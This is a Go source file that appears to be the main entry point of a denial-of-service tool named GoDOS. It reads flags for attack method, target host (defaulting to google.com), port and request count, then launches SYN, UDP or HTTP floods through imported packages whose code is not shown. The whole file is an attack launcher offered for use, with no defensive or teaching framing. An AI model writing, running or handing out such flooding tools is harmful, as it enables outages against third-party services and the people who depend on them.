package main

import (
	"flag"
	"fmt"
	"os"

	"github.com/cowsaymoe/GoDOS/pkg/httpFlood"
	synFlood "github.com/cowsaymoe/GoDOS/pkg/syn_flood"
	udpFlood "github.com/cowsaymoe/GoDOS/pkg/udp_flood"
)

func main() {
	attackmethod := flag.String("m", "SYN", "Attack method")
	target := flag.String("t", "google.com", "Target")
	port := flag.Int("p", 80, "Port")
	httpmethod := flag.String("ht", "GET", "HTTP method")
	requests := flag.Int("r", 5, "Number of requests")
	reqsize := flag.Int("s", 10, "Request size")
	flag.Parse()

	fmt.Println("Running attack on", *target, "with", *requests, "requests")

	// check for attack type
	if *attackmethod == "HTTP" {
		httpFlood.HTTPflood(*target, *httpmethod, *requests, *reqsize)
	} else if *attackmethod == "UDP" {
		udpFlood.DOS(*target, 6)
	} else if *attackmethod == "SYN" {
		synFlood.DOS(*target, *port, 6, *reqsize)
	} else {
		print("Invalid attack type")
		os.Exit(1)
	}
}
